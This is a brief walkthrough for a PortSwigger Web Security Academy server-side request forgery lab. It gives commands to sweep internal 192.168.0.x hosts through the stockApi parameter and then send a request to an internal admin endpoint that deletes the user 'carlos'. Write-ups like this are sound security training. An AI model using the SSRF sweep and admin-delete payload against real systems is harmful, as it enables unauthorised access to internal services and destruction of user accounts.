# Basic SSRF against another back-end system

https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system

## Exploit

1. `python -m lib.ssrf.sweep <lab-url> --path /product/stock --param stockApi --target-path /admin --list internal`
2. Read the table; the one host answering 200 (differing length) is the admin interface.
3. `python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target 'http://192.168.0.<X>:8080/admin/delete?username=carlos'`
